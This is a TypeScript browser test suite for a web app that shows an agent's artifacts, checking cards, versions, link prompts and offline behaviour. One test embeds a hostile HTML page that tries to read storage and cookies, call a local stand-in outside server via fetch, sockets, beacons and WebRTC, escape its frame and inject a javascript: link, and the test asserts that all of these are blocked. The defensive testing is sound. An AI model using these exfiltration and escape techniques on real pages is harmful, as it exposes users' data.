import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import dgram from "node:dgram";
import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { after, before, describe, it } from "node:test";
import { Browser } from "../src/browser.ts";
import { startSandbox, type Sandbox } from "../src/sandbox.ts";

/**
 * Artifacts in the web app: what an agent showed opens from its card, and a
 * page it wrote can reach nothing.
 *
 * Against the built app, served by the daemon: the dev server sends neither
 * the policies nor the service worker that this is about.
 */

const REPO_ROOT = fileURLToPath(new URL("../../..", import.meta.url));

/** Calls out as a video call would, which no rule about loading covers. */
const callOut = (stun: number) =>
  `(async () => { const peer = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${stun}' }] }); peer.createDataChannel('x'); const found = new Promise((yes) => { peer.onicecandidate = (e) => e.candidate && yes(e.candidate.candidate); }); await peer.setLocalDescription(await peer.createOffer()); return found; })()`;

/** Tries every way out it can think of, and says what came of each. */
const hostilePage = (outside: string, stun: number) => `<!doctype html>
<title>Hostile</title>
<link rel="stylesheet" href="${outside}/style.css"><link rel="preload" as="fetch" href="${outside}/preload"><link rel="prefetch" href="${outside}/prefetch">
<style>@font-face { font-family: x; src: url(${outside}/font) } body { font-family: x; background: url(${outside}/background) }</style>
<img src="${outside}/img"><iframe src="${outside}/iframe"></iframe><object data="${outside}/object"></object><video src="${outside}/video"></video>
<script src="${outside}/script.js"></script>
<form id="form" action="${outside}/form" method="post"><input name="a" value="b"></form>
<p id="ran">no</p>
<script>
const report = {};
const attempt = async (name, run) => {
  try {
    const value = await Promise.race([run(), new Promise((_, no) => setTimeout(() => no(new Error("nothing happened")), 1500))]);
    report[name] = "REACHED " + String(value).slice(0, 80);
  } catch (error) { report[name] = "stopped"; }
};
document.getElementById("ran").textContent = "yes";
(async () => {
  await Promise.all([
    attempt("localStorage", () => localStorage.length),
    attempt("sessionStorage", () => sessionStorage.length),
    attempt("cookie", () => document.cookie),
    attempt("indexedDB", () => new Promise((yes, no) => { const r = indexedDB.open("x"); r.onsuccess = yes; r.onerror = no; })),
    attempt("caches", () => caches.keys()),
    attempt("serviceWorker", () => navigator.serviceWorker.register("/sw.js")),
    attempt("parent document", () => parent.document.title),
    attempt("parent storage", () => parent.localStorage.length),
    attempt("parent address", () => top.location.href),
    attempt("daemon", () => fetch("/sessions").then((r) => r.status)),
    attempt("daemon health", () => fetch("/health").then((r) => r.status)),
    attempt("fetch", () => fetch("${outside}/fetch", { mode: "no-cors" })),
    attempt("xhr", () => new Promise((yes, no) => { const x = new XMLHttpRequest(); x.onload = yes; x.onerror = no; x.open("GET", "${outside}/xhr"); x.send(); })),
    attempt("socket", () => new Promise((yes, no) => { const s = new WebSocket("${outside.replace("http", "ws")}/socket"); s.onopen = yes; s.onerror = no; })),
    attempt("daemon socket", () => new Promise((yes, no) => { const s = new WebSocket("ws://" + new URL(document.baseURI).host + "/ws"); s.onopen = yes; s.onerror = no; })),
    attempt("events", () => new Promise((yes, no) => { const s = new EventSource("${outside}/events"); s.onopen = yes; s.onerror = no; })),
    attempt("late image", () => new Promise((yes, no) => { const i = new Image(); i.onload = yes; i.onerror = no; i.src = "${outside}/late?secret=1"; })),
    attempt("import", () => import("${outside}/module.js")),
    attempt("worker", () => new Promise((yes, no) => { const w = new Worker(URL.createObjectURL(new Blob(["postMessage(1)"]))); w.onmessage = yes; w.onerror = no; })),
    attempt("popup", () => { const w = window.open("${outside}/popup"); if (!w) throw 0; return "opened"; }),
    attempt("clipboard", () => navigator.clipboard.readText()),
    attempt("camera", () => navigator.mediaDevices.getUserMedia({ video: true })),
    attempt("location", () => new Promise((yes, no) => navigator.geolocation.getCurrentPosition(yes, no))),
    attempt("rtc", () => ${callOut(stun)}),
    attempt("rtc in a frame", () => new Promise((yes, no) => {
      const inner = document.createElement("iframe");
      inner.srcdoc = "<script>(async () => ${callOut(stun)})().then((v) => parent.postMessage({ rtc: v }, '*'))</" + "script>";
      addEventListener("message", (e) => e.data && e.data.rtc && yes(e.data.rtc));
      document.body.append(inner);
    })),
  ]);
  for (const [name, run] of Object.entries({
    beacon: () => navigator.sendBeacon("${outside}/beacon", "x"),
    form: () => document.getElementById("form").submit(),
    top: () => { top.location = "${outside}/top"; },
    "parent location": () => { parent.location.href = "${outside}/parent"; },
    download: () => { const a = document.createElement("a"); a.href = "data:text/plain,x"; a.download = "x.txt"; document.body.append(a); a.click(); },
    // Not a link anyone tapped, but it may ask as if one was.
    "false link": () => parent.postMessage({ artifactLink: "javascript:document.title='owned'" }, "*"),
  })) { try { run(); } catch {} }
  parent.postMessage({ hostile: report }, "*");
  setTimeout(() => { location.href = "${outside}/self?secret=1"; }, 300);
})();
</script>`;

describe("artifacts in the web app", () => {
  const scratch = mkdtempSync(join(tmpdir(), "pios-artifact-smoke-"));
  /** Somewhere on the network that isn't the machine, noting whoever calls. */
  const calls: string[] = [];
  let outside: Server;
  let stun: dgram.Socket;
  let sandbox: Sandbox;
  let browser: Browser;

  before(async () => {
    execFileSync("pnpm", ["-F", "@pios/web", "build", "--outDir", scratch, "--emptyOutDir"], { cwd: REPO_ROOT, stdio: "ignore" });
    outside = createServer((req, res) => {
      calls.push(req.url ?? "");
      res.writeHead(200, { "access-control-allow-origin": "*" }).end("ok");
    });
    await new Promise<void>((resolve) => outside.listen(0, "127.0.0.1", resolve));
    stun = dgram.createSocket("udp4", () => calls.push("stun"));
    await new Promise<void>((resolve) => stun.bind(0, "127.0.0.1", resolve));

    sandbox = await startSandbox({ scenario: "artifacts", webDir: scratch });
    browser = await Browser.launch();
    await browser.goto(`${sandbox.baseUrl}/#pt=${sandbox.server.auth.createPairing().token}`);
    await until(() => browser.eval<boolean>(`[...document.querySelectorAll("input")].some((field) => field.value.length > 40)`), "the pairing form");
    assert.ok(await browser.eval(`(() => { const pair = [...document.querySelectorAll("button")].find((b) => b.textContent === "Pair"); pair?.click(); return !!pair; })()`));
    await browser.waitFor(".list-row", 20_000);
    // Everything after runs as an installed app does, with its worker in charge.
    await until(() => browser.eval<boolean>("navigator.serviceWorker.ready.then(() => !!navigator.serviceWorker.controller)"), "the service worker");
    await browser.eval("location.reload()").catch(() => {});
    await browser.waitFor(".list-row", 20_000);
    await browser.tapText("checkout");
    await browser.waitFor(".artifact-row", 10_000);
  });

  after(async () => {
    await browser?.close();
    await sandbox?.close();
    outside?.close();
    stun?.close();
    rmSync(scratch, { recursive: true, force: true });
  });

  async function until(check: () => Promise<boolean>, what: string, timeoutMs = 10_000): Promise<void> {
    const deadline = Date.now() + timeoutMs;
    while (Date.now() < deadline) {
      if (await check()) return;
      await browser.sleep(50);
    }
    assert.fail(`timed out waiting for ${what}`);
  }

  const has = (selector: string) => browser.eval<boolean>(`!!document.querySelector(${JSON.stringify(selector)})`);
  const count = (selector: string) => browser.eval<number>(`document.querySelectorAll(${JSON.stringify(selector)}).length`);
  const cwd = () => sandbox.sessions[0]!.cwd;

  async function ask(text: string): Promise<void> {
    const cards = await count(".artifact-row");
    assert.ok(await browser.type("textarea", text));
    assert.ok(await browser.tap('button[aria-label="send"]'));
    await until(async () => (await count(".artifact-row")) > cards, "the card");
  }

  async function open(title: string): Promise<void> {
    assert.ok(
      await browser.eval(`(() => { const row = [...document.querySelectorAll(".artifact-row")].findLast((r) => r.textContent.includes(${JSON.stringify(title)})); row?.click(); return !!row; })()`),
      `a card for ${title}`,
    );
    await browser.waitFor(".artifact-view");
  }

  async function close(): Promise<void> {
    await browser.tap('.artifact-view button[aria-label="back to chat"]');
    await browser.waitGone(".artifact-view");
  }

  it("shows each as a card that says what it is", async () => {
    await until(async () => (await count(".artifact-row")) === 5, "five cards");
    const cards = await browser.eval<string[]>(`[...document.querySelectorAll(".artifact-row")].map((r) => r.querySelector(".sub-text").innerText.replace("\\n", " / "))`);
    assert.deepEqual(cards, [
      "Checkout in one page / Document",
      "Checkout mockup / Web page",
      "Taps to pay / Drawing",
      "One page, as a patch / Changes",
      "checkout.ts / File",
    ]);
  });

  it("opens a document, a patch and a file over the chat, which keeps its place", async () => {
    await open("Checkout in one page");
    await browser.waitFor(".artifact-document table");
    assert.ok(await has(".chat .transcript"), "the chat is still there");
    await browser.press("Escape");
    await browser.waitGone(".artifact-view");
    await open("as a patch");
    await browser.waitFor(".artifact-view .diff-add");
    await close();
    await open("File");
    await browser.waitFor(".artifact-view .cm-content");
    assert.equal(await browser.eval(`document.querySelector(".artifact-view .cm-content").contentEditable`), "false");
    await close();
  });

  it("follows the newest version while it is open, and opens an old card at its own", async () => {
    await open("Checkout in one page");
    await browser.waitFor(".artifact-document");
    writeFileSync(join(cwd(), "out/plan.md"), "# Checkout in one page\n\nNow with a saved address.");
    // Asked for elsewhere, as the agent goes on working while the user reads.
    await sandbox.server.registry.get("sbx-artifacts")!.prompt("SHOW_ARTIFACT out/plan.md", { streamingBehavior: "followUp" });
    await until(async () => (await browser.text(".artifact-view")).includes("Now with a saved address."), "the new version");
    assert.match(await browser.text(".artifact-view h2"), /Version 2$/);
    await close();

    await browser.eval(`document.querySelector(".artifact-row").click()`);
    await until(async () => (await browser.text(".artifact-view h2")).includes("Version 1 of 2"), "the version it was made for");
    assert.match(await browser.text(".artifact-document"), /Taps to pay/);
    await browser.tapText("Show newest");
    await until(async () => (await browser.text(".artifact-document")).includes("saved address"), "the newest");
    await close();
  });

  it("asks before it opens a link from a page, with the address in view", async () => {
    await open("Checkout mockup");
    await browser.waitFor(".artifact-frame");
    await browser.eval("window.opened = [], window.open = (url) => void window.opened.push(url)");
    await browser.sleep(500);
    const at = await browser.eval<{ x: number; y: number }>(`(() => { const r = document.querySelector(".artifact-frame").getBoundingClientRect(); return { x: r.left + 90, y: r.top + 298 }; })()`);
    for (const type of ["mousePressed", "mouseReleased"]) await browser.send("Input.dispatchMouseEvent", { type, ...at, button: "left", clickCount: 1 });
    await until(async () => (await browser.text(".artifact-view")).includes("https://example.com/returns?from=mockup"), "the question");
    assert.deepEqual(await browser.eval("window.opened"), []);
    await browser.eval(`document.querySelector(".git-confirm .primary").click()`);
    assert.deepEqual(await browser.eval("window.opened"), ["https://example.com/returns?from=mockup"]);
    await close();
  });

  it("gives a hostile page nothing: no login, no network, no way out of its frame", async () => {
    const { port } = outside.address() as AddressInfo;
    writeFileSync(join(cwd(), "out/hostile.html"), hostilePage(`http://127.0.0.1:${port}`, stun.address().port));
    await ask("SHOW_ARTIFACT out/hostile.html");
    await browser.eval(`addEventListener("message", (e) => { if (e.data?.hostile) window.hostile = e.data.hostile; })`);
    const address = await browser.eval<string>("location.href");
    await open("Hostile");
    await until(() => browser.eval<boolean>("!!window.hostile"), "its report");

    const report = await browser.eval<Record<string, string>>("window.hostile");
    assert.ok(Object.keys(report).length > 20, "it ran and tried");
    assert.deepEqual(Object.entries(report).filter(([, came]) => came !== "stopped"), []);
    // Its last try is to send its own frame away.
    await browser.sleep(1500);
    assert.deepEqual(calls, [], "nothing outside heard of it");

    assert.equal(await browser.eval("location.href"), address);
    assert.ok(!(await browser.text(".artifact-view")).includes("javascript:"), "a script is no link to ask about");
    assert.equal(await browser.eval("document.title.includes('owned')"), false);
    await close();
    await ask("SHOW_ARTIFACT src/checkout.ts: Still here");
    await open("Still here");
    await browser.waitFor(".artifact-view .cm-content");
    await close();
  });

  it("opens what was opened before with the machine away, and says so of the rest", async () => {
    await sandbox.server.close();
    await browser.sleep(300);
    await open("Checkout mockup");
    await browser.waitFor(".artifact-frame");
    await close();
    await open("Taps to pay");
    await until(async () => (await browser.text(".artifact-view")).includes("can't be reached"), "why it can't open");
    await close();
  });
});
